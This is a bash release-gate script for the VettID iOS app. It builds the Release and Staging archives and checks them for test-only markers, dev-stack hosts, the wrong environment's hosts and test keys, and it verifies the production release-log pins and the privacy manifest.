#!/usr/bin/env bash
# Release check (IOS-PLAN §5, I0.1): the counterpart of vettid-android's
# checkReleaseApk and checkStagingApk.
#
# Archives the Release and Staging configurations unsigned and fails when
# either app carries:
#   - a TEST-only marker (the VettIDTesting package, VettIDData's
#     VettIDDataTesting target, VettIDKeys's VettIDKeysTesting target with
#     the software phone key, VettIDAltChan's VettIDAltChanTesting target
#     with the TEST iOS attester and the dev stack's helpers, the TEST
#     attester's App ID, the VettIDDevStack app's wiring and the symbols of
#     the TEST attester and the software keys),
#   - a dev-stack address or a debug-only tool,
#   - the other environment's hosts,
#   - the VAULT-MESSAGING §16 TEST manifest key (a canary manifest is
#     accepted only under the keys the build pins),
# or lacks its own account host, the Secure Enclave phone key or the JSON
# document type a canary manifest is opened with, or its configuration's app
# icon or the privacy manifest (what App Store Connect needs), or has another
# bundle id,
# or is not signed for App Attest's production environment, or does not say
# its own environment (VettIDEnvironment production in Release, staging in
# Staging). Neither app may hold the release log check's synthetic TEST
# material (IOS-PLAN §4.22): the synthetic TrustedRoot's bytes, or any synthetic public key as raw bytes, SubjectPublicKeyInfo
# DER, base64 or hex (scripts/synthetic-scan.py derives the patterns, as the check runs, from the vectors' synthetic/
# directory in VettIDAttestation's test resources, which no app bundles). The archives
# must hold the VettID app alone; the VettID and VettIDStagingUITests
# schemes must not name the VettIDDevStack app or its UI tests (IOS-PLAN
# §8 exit I1 (a): built by its own scheme, in the DevStack configuration);
# the VettID target must link no `*Testing` product and compile no file of
# AppDevStack/; and the VettIDDevStack targets must be simulator only.
#
# A Release archive must also carry the production pins of the release log check (IOS-PLAN §4.22, VAULT-RELEASES §7.1
# step 2), derived from the compiled app and not only from its marker (check_release_log_pinned, which says exactly what
# is and is not confirmed: the bundled TrustedRoot and pins, the loader's constants in the executable, no staging root in
# any file, the marker). It does not prove that AppEnvironment maps production to the pins: the unit tests hold that. That
# gate runs on every archive of this check, and fails the check with --ship or without; scripts/testflight-archive.sh
# Release runs it on its archive, and the VettID target's "Release log gate" build phase fails every Release archive
# (Xcode's Product > Archive, `xcodebuild archive`) that does not pass it, with no escape. check_app_target requires that
# phase to be the target's only script phase (its script sandbox is off).
#
#   scripts/release-check.sh              build both, check both
#   scripts/release-check.sh --self-test  also plant a TEST string and a
#                                         staging host in a copy of each
#                                         app and require the check to fail
#   scripts/release-check.sh --ship       the same (the release log gate
#                                         always runs; kept for the callers)
#   scripts/release-check.sh --release-log-gate <VettID.app>
#                                         that gate alone, on a built app
#   scripts/release-check.sh --no-production-pins <VettID.app>
#                                         the mirror check alone, on a built Staging app (a Staging archive of
#                                         scripts/testflight-archive.sh goes through it before it is kept)
set -euo pipefail

# The repository root, whatever the caller's directory is (Xcode runs the build phase in the project directory).
REPO_ROOT=$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)
PINNED_BUNDLE_ID=com.vettid.app

# The release log check's synthetic TEST material (IOS-PLAN §4.22): the vectors' synthetic/ directory, the scan's only
# pattern source (in the test target's resources, never in an app: the scan itself refuses an app that holds them).
SYNTHETIC_DIR=Packages/VettIDAttestation/Tests/VettIDAttestationTests/Resources/releaselog-vectors/synthetic

# check_no_synthetic <app>: every file of the app, as bytes, holds none of the synthetic root or keys in any encoding.
check_no_synthetic() {
  python3 -I "${REPO_ROOT}/scripts/synthetic-scan.py" "${REPO_ROOT}/${SYNTHETIC_DIR}" "$1"
}

# The production release log pins every Release app must carry (the VettID target's ReleaseLogPins/releaselog-pins-production,
# vettid.org vault/release-log/production at commit d93357045d5dd805551ba9cc41b38c2c8eeed377; ReleaseLogPinned.production
# holds the same constants in code). The one place this script names them.
PINNED_ROOT_SHA256=6494e21ea73fa7ee769f85f57d5a3e6a08725eae1e38c755fc3517c9e6bc0b66
PINNED_ROOT_SIZE=6787
PINNED_CHANNEL=production
# The folder of the pins in the app (a resource of the VettID target in Release only; project.yml), also a constant of
# ReleaseLogPinned.productionDirectory.
PINS_DIR=releaselog-pins-production
PINNED_HOST=rekor.sigstore.dev
PINNED_FROM_SERIAL=1
STAGING_ROOT_SHA256=44deb991d4bbf2150751ccee235d9810bce4434383c26d8898c1bcadbace6ed8
STAGING_HOST=rekor.sigstage.dev

# show_name <relative path>: the path as one line of text. A name that holds a newline or a backslash (a file may) is shown with
# those written as \n and \\, so that every name stays one line and none is mistaken for two.
show_name() {
  local name=$1
  name=${name//\\/\\\\}
  printf '%s\n' "${name//$'\n'/\\n}"
}

# files_with_sha256 <app> <sha256>: the app's regular files (relative paths, through show_name) whose sha256 it is. Fails,
# printing why, when the app cannot be enumerated or a file cannot be read: "could not look" is a failure, never "found
# nothing". The names come from the file system, never from a tool's printed output (shasum writes a backslash or a newline
# in a name as an escape, which would hide the file).
files_with_sha256() {
  local app=$1 hash=$2
  python3 -I - "${app}" "${hash}" <<'PY'
import hashlib, os, stat, sys
app, want = sys.argv[1], sys.argv[2]
def fail(err):
    sys.stderr.write("could not hash every file of %s: %s\n" % (app, err))
    sys.exit(1)
def walk_error(e):
    fail(e)
for top, dirs, files in os.walk(app, onerror=walk_error, followlinks=False):
    for name in files:
        path = os.path.join(top, name)
        try:
            if not stat.S_ISREG(os.lstat(path).st_mode):
                continue
            h = hashlib.sha256()
            with open(path, "rb") as f:
                for chunk in iter(lambda: f.read(1 << 20), b""):
                    h.update(chunk)
        except OSError as e:
            fail(e)
        if h.hexdigest() == want:
            rel = os.path.relpath(path, app).replace("\\", "\\\\").replace("\n", "\\n")
            sys.stdout.write(rel + "\n")
PY
}

# files_naming <app> <text>: the app's files (relative paths, through show_name) that contain the bytes [text]. grep's status 1
# is "none"; any other failure (2: an unreadable file or directory) fails with the reason.
files_naming() {
  local app=$1 text=$2 listing errf line rc=0
  errf=$(mktemp)
  listing=$(mktemp)
  grep -rlaF --null -- "${text}" "${app}" 2>"${errf}" >"${listing}" || rc=$?
  if [[ ${rc} -gt 1 ]]; then
    echo "could not search every file of ${app}: $(head -n 1 "${errf}")" >&2
    rm -f "${errf}" "${listing}"
    return 1
  fi
  while IFS= read -r -d '' line; do show_name "${line#"${app}/"}"; done <"${listing}"
  rm -f "${errf}" "${listing}"
}

# entries_named <app> <name> [-iname]: the app's entries of that name of any type (a symbolic link named so counts), through
# show_name; with -iname, entries whose name matches in any case; fails when the app cannot be enumerated.
entries_named() {
  local app=$1 name=$2 match=${3:--name} listing errf line
  errf=$(mktemp)
  listing=$(mktemp)
  if ! find "${app}" "${match}" "${name}" -print0 2>"${errf}" >"${listing}"; then
    echo "could not enumerate ${app}: $(head -n 1 "${errf}")" >&2
    rm -f "${errf}" "${listing}"
    return 1
  fi
  while IFS= read -r -d '' line; do show_name "${line#"${app}/"}"; done <"${listing}"
  rm -f "${errf}" "${listing}"
}

# trim_app_path <variable> <path>: sets the variable to the path without its trailing slashes (a lone "/" stays), so that
# `app/` with app a symbolic link is judged as the link it is, and the path is a right prefix of the relative names listed.
trim_app_path() {
  local trimmed=$2
  while [[ "${trimmed}" == */ && "${trimmed}" != / ]]; do trimmed=${trimmed%/}; done
  printf -v "$1" '%s' "${trimmed}"
}

# require_app_dir <app>: the app path is a real directory, never a symbolic link (a link could point at a good app now and
# at another later, and find would not descend into it) and never a file.
require_app_dir() {
  local app
  trim_app_path app "$1"
  if [[ "${app}" == / ]]; then
    echo "${app}: the app path is the root directory, expected the app folder itself" >&2
    return 1
  fi
  # `link/.` and `link/..` name what the link points at (or its parent) without being the link: only the app folder's own
  # name is accepted as the last component.
  if [[ "${app##*/}" == . || "${app##*/}" == .. ]]; then
    echo "${app}: the app path ends in '${app##*/}', expected the app folder itself" >&2
    return 1
  fi
  if [[ -L "${app}" ]]; then
    echo "${app}: the app path is a symbolic link, expected the app folder itself" >&2
    return 1
  fi
  if [[ ! -d "${app}" ]]; then
    echo "${app}: the app path is not a directory" >&2
    return 1
  fi
}

# check_no_production_pins <app>: a Staging (or Debug) app carries no production pins: no file whose sha256 is the production
# root's, and no entry named releaselog-pins-production of any type, a symbolic link included (VAULT-RELEASES §7.1, IOS-PLAN
# §4.22: each build carries its own environment's root only). The root's hash is PINNED_ROOT_SHA256, or the optional second argument when given (the self-test's).
check_no_production_pins() {
  local app hash=${2:-${PINNED_ROOT_SHA256}} problems=() f out
  trim_app_path app "$1"
  require_app_dir "${app}" || return 1
  if out=$(files_with_sha256 "${app}" "${hash}" 2>&1); then
    while IFS= read -r f; do [[ -z "${f}" ]] || problems+=("a production release log root is in the app (sha256 ${hash:0:8}…): ${f}"); done <<<"${out}"
  else
    problems+=("${out}")
  fi
  if out=$(entries_named "${app}" "${PINS_DIR}" -iname 2>&1); then
    while IFS= read -r f; do [[ -z "${f}" ]] || problems+=("the app holds a ${PINS_DIR} entry: ${f}"); done <<<"${out}"
  else
    problems+=("${out}")
  fi
  if [[ ${#problems[@]} -gt 0 ]]; then
    local p
    for p in "${problems[@]}"; do echo "${app}: ${p}" >&2; done
    return 1
  fi
  echo "${app}: no production release log pins"
}

# check_release_log_pinned <app> [staging root sha256]: what a Release app must carry for production's release log pins. Confirmed, from the
# compiled app: the app's top-level releaselog-pins-production folder (the only one in the app) holds the
# TrustedRoot of the pinned sha256 and size listing https://rekor.sigstore.dev, and pins.json with the production channel,
# that host and the integer cutover serial 1 (types checked, as the loader reads them); the app executable holds the pinned
# sha256 hex and the "releaselog-pins-production" folder name as literals (the loader's constants, so the code that loads the pins
# is in the binary); no regular file of the app is the staging root or contains "sigstage.dev"; and the Info.plist marker
# says "pinned". NOT confirmed: that AppEnvironment maps production to those pins and that nothing returns nil in their
# place (a later `case .production: nil` would pass this gate); the unit tests (AppEnvironmentTests, ReleaseLogPinnedTests,
# ReleaseLogWiringTests) hold that wiring. Every problem is printed; any fails the check. Needs only macOS tools and
# python3 (it also runs in the VettID target's build phase).
check_release_log_pinned() {
  local app staging_hash=${2:-${STAGING_ROOT_SHA256}} state problems=() pins_dir copies
  trim_app_path app "$1"
  require_app_dir "${app}" || return 1
  pins_dir="${app}/${PINS_DIR}"
  # Every entry whose name is that name in any case, of any type (a symbolic link named so is one too), anywhere in the app: the
  # whole enumeration must be the one top-level entry of exactly that name (an entry of another case, which a case-insensitive
  # volume would also find through the exact name, is refused, and so is a missing or a second one).
  local found
  if found=$(entries_named "${app}" "${PINS_DIR}" -iname 2>&1); then
    copies=$(grep -c . <<<"${found}" || true)
    if [[ "${found}" == "${PINS_DIR}" ]]; then
      :
    elif [[ "${copies}" -gt 1 ]]; then
      problems+=("${copies} ${PINS_DIR} folders in the app (any case: ${found//$'\n'/, }), expected exactly one at its top level")
    elif [[ "${copies}" -eq 1 ]]; then
      problems+=("the one ${PINS_DIR} entry in the app is at ${found}, expected at its top level, named exactly so")
    elif [[ -e "${pins_dir}" ]]; then
      problems+=("the app's listing holds no ${PINS_DIR} entry though ${pins_dir} exists, expected it at its top level")
    fi
  else
    problems+=("${found}")
  fi
  local root="${pins_dir}/trusted_root.json" pins="${pins_dir}/pins.json"
  # The pins folder, and the two files in it, are real (never symbolic links, which could point at the right bytes elsewhere
  # now and at others later); only a real file is read.
  local pins_link=0 root_ok=0 pins_ok=0
  if [[ -L "${pins_dir}" ]]; then
    pins_link=1
    problems+=("${PINS_DIR} is a symbolic link, expected a real folder")
  elif [[ ! -d "${pins_dir}" ]]; then
    problems+=("the app holds no ${PINS_DIR} folder at its top level")
  fi
  # The folder lists exactly the two files, by their exact names (an entry of another case, or any other entry, is refused).
  if [[ ${pins_link} -eq 0 && -d "${pins_dir}" ]]; then
    local names
    if names=$(find "${pins_dir}" -mindepth 1 -maxdepth 1 -print0 2>&1 | while IFS= read -r -d '' f; do show_name "${f##*/}"; done | LC_ALL=C sort); then
      [[ "${names}" == $'pins.json\ntrusted_root.json' ]] ||
        problems+=("${PINS_DIR} lists '${names//$'\n'/, }', expected exactly pins.json and trusted_root.json")
    else
      problems+=("could not list ${PINS_DIR}")
    fi
  fi
  if [[ ${pins_link} -eq 0 ]]; then
    if [[ -L "${root}" ]]; then
      problems+=("${PINS_DIR}/trusted_root.json is a symbolic link, expected a regular file")
    elif [[ ! -f "${root}" ]]; then
      problems+=("the production TrustedRoot (${PINS_DIR}/trusted_root.json) is not bundled")
    else
      root_ok=1
    fi
    if [[ -L "${pins}" ]]; then
      problems+=("${PINS_DIR}/pins.json is a symbolic link, expected a regular file")
    elif [[ ! -f "${pins}" ]]; then
      problems+=("the production pins (${PINS_DIR}/pins.json) are not bundled")
    else
      pins_ok=1
    fi
  fi
  if [[ ${root_ok} -eq 1 ]]; then
    local sum
    sum=$(shasum -a 256 "${root}" | cut -d' ' -f1)
    [[ "${sum}" == "${PINNED_ROOT_SHA256}" ]] || problems+=("the bundled TrustedRoot has sha256 ${sum}, expected ${PINNED_ROOT_SHA256}")
    [[ "$(wc -c <"${root}" | tr -d ' ')" == "${PINNED_ROOT_SIZE}" ]] || problems+=("the bundled TrustedRoot is not ${PINNED_ROOT_SIZE} bytes")
    local i=0 url found=0
    while url=$(plutil -extract "tlogs.${i}.baseUrl" raw -o - "${root}" 2>/dev/null); do
      [[ "${url}" != "https://${PINNED_HOST}" ]] || found=1
      i=$((i + 1))
    done
    [[ ${found} -eq 1 ]] || problems+=("the bundled TrustedRoot lists no tlog with baseUrl https://${PINNED_HOST}")
  fi
  if [[ ${pins_ok} -eq 1 ]]; then
    local msg
    if ! msg=$(python3 -I - "${pins}" "${PINNED_CHANNEL}" "${PINNED_HOST}" "${PINNED_FROM_SERIAL}" 2>&1 <<'PY'
import json, sys
path, channel, host, serial = sys.argv[1], sys.argv[2], sys.argv[3], int(sys.argv[4])
try:
    d = json.load(open(path))
except Exception as e:
    sys.exit("the bundled pins do not parse: %s" % e)
if not isinstance(d, dict):
    sys.exit("the bundled pins are not an object")
bad = []
if not isinstance(d.get("channel"), str) or d["channel"] != channel:
    bad.append("channel %r, expected the string %s" % (d.get("channel"), channel))
if not isinstance(d.get("host"), str) or d["host"] != host:
    bad.append("host %r, expected the string %s" % (d.get("host"), host))
v = d.get("from_serial")
if isinstance(v, bool) or not isinstance(v, int) or v != serial:
    bad.append("from_serial %r, expected the integer %d" % (v, serial))
if bad:
    sys.exit("the bundled pins name " + "; ".join(bad))
PY
    ); then
      problems+=("${msg}")
    fi
  fi
  # The code: the executable holds the loader's constants (the pinned sha256 hex and the resource subdirectory).
  local exe="${app}/VettID" strings_out
  if [[ ! -f "${exe}" ]]; then
    problems+=("the app executable VettID is missing")
  else
    strings_out=$(strings -a "${exe}" 2>/dev/null || true)
    grep -cF "${PINNED_ROOT_SHA256}" <<<"${strings_out}" >/dev/null ||
      problems+=("the app executable does not hold the pinned root sha256 ${PINNED_ROOT_SHA256} (the loader is not in the binary)")
    grep -cF "${PINS_DIR}" <<<"${strings_out}" >/dev/null ||
      problems+=("the app executable does not name ${PINS_DIR} (the loader is not in the binary)")
  fi
  # No staging root in any regular file of a Release app: not by hash, and none containing the staging host's name (no
  # scheme, so that escaped slashes and binaries are caught too).
  local f out
  if out=$(files_with_sha256 "${app}" "${staging_hash}" 2>&1); then
    while IFS= read -r f; do [[ -z "${f}" ]] || problems+=("a staging TrustedRoot is in the Release app (sha256): ${f}"); done <<<"${out}"
  else
    problems+=("${out}")
  fi
  if out=$(files_naming "${app}" "${STAGING_HOST#rekor.}" 2>&1); then
    while IFS= read -r f; do [[ -z "${f}" ]] || problems+=("a staging TrustedRoot is in the Release app (names ${STAGING_HOST#rekor.}): ${f}"); done <<<"${out}"
  else
    problems+=("${out}")
  fi
  # What the archive is: the production app (not another environment's, nor another app), free of the release log check's
  # synthetic TEST material, as --ship already requires of its own archives.
  local v
  v=$(/usr/libexec/PlistBuddy -c 'Print :VettIDEnvironment' "${app}/Info.plist" 2>/dev/null || true)
  [[ "${v}" == production ]] || problems+=("Info.plist VettIDEnvironment is '${v}', expected production")
  v=$(/usr/libexec/PlistBuddy -c 'Print :CFBundleIdentifier' "${app}/Info.plist" 2>/dev/null || true)
  [[ "${v}" == "${PINNED_BUNDLE_ID}" ]] || problems+=("Info.plist CFBundleIdentifier is '${v}', expected ${PINNED_BUNDLE_ID}")
  if ! v=$(check_no_synthetic "${app}" 2>&1 >/dev/null); then
    problems+=("the app holds synthetic release log TEST material: ${v}")
  fi
  state=$(/usr/libexec/PlistBuddy -c 'Print :VettIDReleaseLogProduction' "${app}/Info.plist" 2>/dev/null || true)
  [[ "${state}" == pinned ]] || problems+=("Info.plist VettIDReleaseLogProduction is '${state}', expected pinned")
  if [[ ${#problems[@]} -gt 0 ]]; then
    local p
    for p in "${problems[@]}"; do echo "${app}: NOT SHIPPABLE: ${p}" >&2; done
    echo "${app}: NOT SHIPPABLE: production must pin the release log check (IOS-PLAN §4.22, VAULT-RELEASES §7.1 step 2)." \
      "No Release archive goes to the App Store or TestFlight until it does." >&2
    return 1
  fi
  echo "${app}: production pins the release log check (root ${PINNED_ROOT_SHA256:0:12}…, ${PINNED_HOST}, from serial ${PINNED_FROM_SERIAL})"
}

if [[ "${1:-}" == "--release-log-gate" ]]; then
  [[ -n "${2:-}" ]] || { echo "usage: $0 --release-log-gate <VettID.app>" >&2; exit 2; }
  check_release_log_pinned "$2"
  exit
fi

if [[ "${1:-}" == "--no-production-pins" ]]; then
  [[ -n "${2:-}" ]] || { echo "usage: $0 --no-production-pins <VettID.app>" >&2; exit 2; }
  check_no_production_pins "$2"
  exit
fi

cd "$(dirname "$0")/.."

OUT=build/release-check
SELF_TEST=0
SHIP=0
case "${1:-}" in
  --self-test) SELF_TEST=1 ;;
  --ship) SHIP=1 ;;
  "") ;;
  *) echo "usage: $0 [--self-test | --ship | --release-log-gate <VettID.app> | --no-production-pins <VettID.app>]" >&2; exit 2 ;;
esac

# Strings no Release or Staging app may contain.
# The deterministic randomness hook of VettIDCrypto (debug builds only), VettIDDataTesting's fake, VettIDKeysTesting's
# software keys (IOS-PLAN §6.3: no software phone key in Release or Staging) and VettIDAltChanTesting's TEST iOS
# attester (IOS-PLAN §6.2) carry "VETTID TEST ONLY".
# The VettIDDevStack app's wiring (AppDevStack/DevStackWiring.swift), its launch environment's names, and the type names of
# the TEST attester and the software keys it composes are refused by name too.
TEST_MARKERS=("VettIDTesting" "VettIDDataTesting" "VettIDKeysTesting" "VettIDAltChanTesting" "TESTTEAM00" "VETTID TEST ONLY"
  "DevStackWiring" "VETTID_DEVSTACK" "TestIOSAttester" "SoftwareAppKeyStore" "SoftwarePhoneSecretSource")
# "Scan: another environment", "Keys gone, earlier keys to try", "Held: messages and a call waiting", "Drawer open" and
# "Sharing: rules and grants" and "Control: an ordinary password field" are titles of the onboarding, unlock, owner-check,
# shell, Vault sharing and secret-field screen catalogs (App/Debug, debug builds only); "Xcode
# (development)" is the development builds' "Installed from" line (IOS-PLAN ID15, App/InstalledFromBuild.swift).
DEV_ONLY=("127.0.0.1" "relay.vettid.test" "vettid.start" "vettid.theme" "Component gallery" "Screen catalog"
  "Scan: another environment" "Keys gone, earlier keys to try" "Held: messages and a call waiting" "Drawer open"
  "Sharing: rules and grants" "Control: an ordinary password field"
  "Xcode (development)")

# The public votes site is part of each environment's hosts (IOS-PLAN §4.16): Release requires votes.vettid.org and Staging
# refuses it; Staging requires votes.staging.vettid.org and Release refuses it (it holds "staging.vettid.org").
PRODUCTION_HOSTS=("account.vettid.org" "votes.vettid.org")
STAGING_HOSTS=("staging.vettid.org")
STAGING_REQUIRED_HOSTS=("account.staging.vettid.org" "votes.staging.vettid.org")
# The staging channel's manifest key A (its SPKI and its key id): pinned by Staging and Debug builds only (ID10 of the
# manifest pins; VettIDAttestation's ManifestKeys holds only the production keys).
STAGING_KEYS=("MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAEok8gqeC5VcGx4KL+B5fL7UgENBXf" "e9b3a403423120ac")
# The VAULT-MESSAGING §16 TEST manifest key (private scalar 32 x 0x21, public; its SPKI and key id): the tests sign canary
# manifests with it; no build may pin it, or anyone could sign a canary manifest that build accepts.
TEST_MANIFEST_KEY=("MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAERi26GuT8GpaLTazyDN1tvh" "1edbb48b6669decd")
# The document type a canary manifest is opened with (VAULT-RELEASES §10.1 step 9): it works in Release and Staging too.
DOCUMENT_TYPES=("public.json")

archive() {
  local config=$1
  echo "== archiving ${config} (unsigned)"
  xcodebuild archive \
    -project VettID.xcodeproj -scheme VettID -configuration "${config}" \
    -destination 'generic/platform=iOS' \
    -archivePath "${OUT}/${config}.xcarchive" \
    -derivedDataPath "${OUT}/DerivedData" \
    CODE_SIGNING_ALLOWED=NO CODE_SIGNING_REQUIRED=NO CODE_SIGN_IDENTITY= \
    -quiet
}

# Everything readable in an app bundle: printable strings of each Mach-O
# file, property lists as XML, and every other file as is.
# Every status is checked by hand: callers run this on the left of `&&` or inside `if`, where errexit is off, so a failing
# strings, file or cat must be returned, not ignored.
bundle_text() {
  local app=$1 f out list rc=0
  # The file list first, so that a find that fails is a failure, not a shorter list. One way out, so the list always goes.
  list=$(mktemp) || return 1
  find "${app}" -type f -print0 >"${list}" || { echo "${app}: find failed" >&2; rm -f "${list}"; return 1; }
  while IFS= read -r -d '' f; do
    if [[ "${f}" == "${app}"/Frameworks/WebRTC.framework/WebRTC ]]; then
      # The vendor's media stack (webrtc-sdk, checksum-pinned) holds the loopback address 127.0.0.1 in its strings, a line of its
      # own: that one line is set aside, and everything else it holds is scanned like the rest of the bundle (so a dev host or
      # a TEST marker added to it is refused).
      out=$(strings -a "${f}") || { echo "${app}: strings failed on ${f#"${app}"/}" >&2; rc=1; break; }
      { grep -vxF '127.0.0.1' <<<"${out}" || [[ $? -eq 1 ]]; } || { rc=1; break; }
    elif file -b "${f}" | grep -q 'Mach-O'; then
      strings -a "${f}" || { echo "${app}: strings failed on ${f#"${app}"/}" >&2; rc=1; break; }
    elif [[ "${f}" == *.plist ]]; then
      plutil -convert xml1 -o - "${f}" 2>/dev/null || cat "${f}" || { rc=1; break; }
    else
      cat "${f}" || { echo "${app}: cannot read ${f#"${app}"/}" >&2; rc=1; break; }
    fi
  done <"${list}"
  rm -f "${list}"
  return "${rc}"
}

# check_app <app> <expected bundle id> <required...> -- <forbidden...>
check_app() {
  local app=$1 bundle_id=$2
  shift 2
  local required=() forbidden=()
  while [[ $# -gt 0 && "$1" != "--" ]]; do required+=("$1"); shift; done
  shift
  forbidden=("$@")

  local text
  text=$(mktemp)
  # ALLOWED_TEXTS (newline-separated, set by the caller): exact sentences of the owner-approved texts that name a host for the
  # member; each is removed, whole, before the strings are looked for. Nothing else is: a host anywhere else still counts.
  bundle_text "${app}" >"${text}" || { rm -f "${text}"; return 1; }
  if [[ -n "${ALLOWED_TEXTS:-}" ]]; then
    local sentence
    while IFS= read -r sentence; do
      [[ -n "${sentence}" ]] || continue
      SENTENCE="${sentence}" LC_ALL=C perl -0777 -pi -e 's/\Q$ENV{SENTENCE}\E//g' "${text}"
    done <<<"${ALLOWED_TEXTS}"
  fi

  local problems=()
  local actual
  actual=$(/usr/libexec/PlistBuddy -c 'Print :CFBundleIdentifier' "${app}/Info.plist")
  [[ "${actual}" == "${bundle_id}" ]] || problems+=("bundle id ${actual}, expected ${bundle_id}")
  for s in "${required[@]}"; do
    grep -qF -- "${s}" "${text}" || problems+=("missing '${s}'")
  done
  for s in "${forbidden[@]}"; do
    grep -qF -- "${s}" "${text}" && problems+=("forbidden '${s}'")
  done
  rm -f "${text}"

  if [[ ${#problems[@]} -gt 0 ]]; then
    printf '%s: %s\n' "${app}" "${problems[@]}" >&2
    return 1
  fi
  echo "${app}: ${#forbidden[@]} forbidden strings absent, ${#required[@]} required present"
}

# The Secure Enclave phone key, the only phone key a Release or Staging app may hold (IOS-PLAN §6.3), and the real
# App Attest service (IOS-PLAN §6.2) are linked.
HARDWARE_KEYS=("SecureEnclavePhoneSecretSource" "DeviceCheckAppAttestService")

# check_votes_host <app> <expected>: the site the app reads votes from (IOS-PLAN §4.16) is exactly the environment's own, as
# configured (VettIDVotesHost); a text naming it elsewhere in the app does not stand in for it.
check_votes_host() {
  local app=$1 expected=$2 actual
  actual=$(/usr/libexec/PlistBuddy -c 'Print :VettIDVotesHost' "${app}/Info.plist" 2>/dev/null || true)
  if [[ "${actual}" != "${expected}" ]]; then
    echo "${app}: VettIDVotesHost '${actual}', expected ${expected}" >&2
    return 1
  fi
  echo "${app}: VettIDVotesHost ${expected}"
}

# check_environment <app> <expected>: the environment the app says it is (VettIDEnvironment, from the configuration's
# VETTID_ENVIRONMENT) is the archive's own.
check_environment() {
  local app=$1 expected=$2 actual
  actual=$(/usr/libexec/PlistBuddy -c 'Print :VettIDEnvironment' "${app}/Info.plist" 2>/dev/null || true)
  if [[ "${actual}" != "${expected}" ]]; then
    echo "${app}: VettIDEnvironment '${actual}', expected ${expected}" >&2
    return 1
  fi
  echo "${app}: VettIDEnvironment ${expected}"
}

check_release() {
  # Only Staging sets texts aside: a value in the caller's environment does not reach Release.
  local ALLOWED_TEXTS=
  check_app "$1" com.vettid.app "${PRODUCTION_HOSTS[@]}" "${HARDWARE_KEYS[@]}" "${DOCUMENT_TYPES[@]}" \
    -- "${TEST_MARKERS[@]}" "${DEV_ONLY[@]}" "${STAGING_HOSTS[@]}" "${STAGING_KEYS[@]}" "${TEST_MANIFEST_KEY[@]}" &&
    check_votes_host "$1" votes.vettid.org &&
    check_environment "$1" production
}

# The two owner-approved texts of the Votes screens that name the production site for the member (vote_checking_list and
# vote_checking_site, ANDROID-PLAN 0.1.108 §4 "Votes"): they are text, not a host the app talks to, and only Staging needs them
# set aside (it refuses the production site's name everywhere else, also as a URL or as the configured host).
STAGING_ALLOWED_TEXTS="VettID is checking this vote. It needs the list of services from votes.vettid.org. Check that this phone is online.
VettID is checking this vote. It is waiting for the vote's documents from votes.vettid.org."

check_staging() {
  ALLOWED_TEXTS="${STAGING_ALLOWED_TEXTS}" check_app "$1" com.vettid.app.staging "${STAGING_REQUIRED_HOSTS[@]}" "${HARDWARE_KEYS[@]}" "${DOCUMENT_TYPES[@]}" \
    -- "${TEST_MARKERS[@]}" "${DEV_ONLY[@]}" "${PRODUCTION_HOSTS[@]}" "https://votes.vettid.org" "<string>votes.vettid.org</string>" \
    "${TEST_MANIFEST_KEY[@]}" &&
    check_votes_host "$1" votes.staging.vettid.org &&
    check_environment "$1" staging
}

app_of() { echo "${OUT}/$1.xcarchive/Products/Applications/VettID.app"; }

# What App Store Connect needs in an upload (IOS-PLAN §8 I4): the configuration's app icon, compiled into the asset
# catalog, and the privacy manifest with the reasons for the required-reason APIs the app uses and the data it
# collects.
check_store_files() {
  local app=$1 icon=$2 actual problems=()
  actual=$(/usr/libexec/PlistBuddy -c 'Print :CFBundleIcons:CFBundlePrimaryIcon:CFBundleIconName' "${app}/Info.plist" 2>/dev/null || true)
  [[ "${actual}" == "${icon}" ]] || problems+=("CFBundleIconName '${actual}', expected ${icon}")
  if [[ -f "${app}/Assets.car" ]]; then
    xcrun assetutil --info "${app}/Assets.car" 2>/dev/null | grep -qF "\"${icon}\"" || problems+=("Assets.car without ${icon}")
  else
    problems+=("no Assets.car")
  fi
  # Each category with its own reason (the entries of NSPrivacyAccessedAPITypes, in any order).
  local manifest="${app}/PrivacyInfo.xcprivacy" pairs="" i=0 category
  if [[ -f "${manifest}" ]]; then
    while category=$(/usr/libexec/PlistBuddy -c "Print :NSPrivacyAccessedAPITypes:${i}:NSPrivacyAccessedAPIType" "${manifest}" 2>/dev/null); do
      pairs+="${category}=$(/usr/libexec/PlistBuddy -c "Print :NSPrivacyAccessedAPITypes:${i}:NSPrivacyAccessedAPITypeReasons" "${manifest}" 2>/dev/null | tr -d ' \n')"$'\n'
      i=$((i + 1))
    done
    for pair in NSPrivacyAccessedAPICategoryUserDefaults=CA92.1 NSPrivacyAccessedAPICategoryFileTimestamp=C617.1; do
      grep -q "^${pair%%=*}=Array{.*${pair#*=}.*}$" <<<"${pairs}" || problems+=("privacy manifest without ${pair%%=*} reason ${pair#*=}")
    done
    # The data the member API can read (email, name, account ids, the app key), declared as the App Privacy answers say.
    local collected
    collected=$(plutil -extract NSPrivacyCollectedDataTypes xml1 -o - "${manifest}" 2>/dev/null || true)
    for t in EmailAddress Name UserID DeviceID; do
      grep -qF "<string>NSPrivacyCollectedDataType${t}</string>" <<<"${collected}" ||
        problems+=("privacy manifest does not declare NSPrivacyCollectedDataType${t}")
    done
    # Each declared type linked to the member and never used for tracking.
    i=0
    while category=$(/usr/libexec/PlistBuddy -c "Print :NSPrivacyCollectedDataTypes:${i}:NSPrivacyCollectedDataType" "${manifest}" 2>/dev/null); do
      [[ $(/usr/libexec/PlistBuddy -c "Print :NSPrivacyCollectedDataTypes:${i}:NSPrivacyCollectedDataTypeTracking" "${manifest}" 2>/dev/null) == false ]] ||
        problems+=("privacy manifest: ${category} not declared as untracked")
      [[ $(/usr/libexec/PlistBuddy -c "Print :NSPrivacyCollectedDataTypes:${i}:NSPrivacyCollectedDataTypeLinked" "${manifest}" 2>/dev/null) == true ]] ||
        problems+=("privacy manifest: ${category} not declared as linked")
      i=$((i + 1))
    done
  else
    problems+=("no PrivacyInfo.xcprivacy")
  fi
  if [[ ${#problems[@]} -gt 0 ]]; then
    for p in "${problems[@]}"; do echo "${app}: ${p}" >&2; done
    return 1
  fi
  echo "${app}: icon ${icon} and the privacy manifest present"
}

# The document types the shipping Info.plist declares, whole (normalised JSON), and the exported types it declares (none):
# one place for both. A canary manifest is opened with VettID as JSON, at rank Alternate, a viewer (VAULT-RELEASES §10.1
# step 9); narrowing it to a type of VettID's own waits for the release tooling to write one. A second entry, a
# wider type, another rank or an exported type of the app's own (one claiming the json extension, say) is refused.
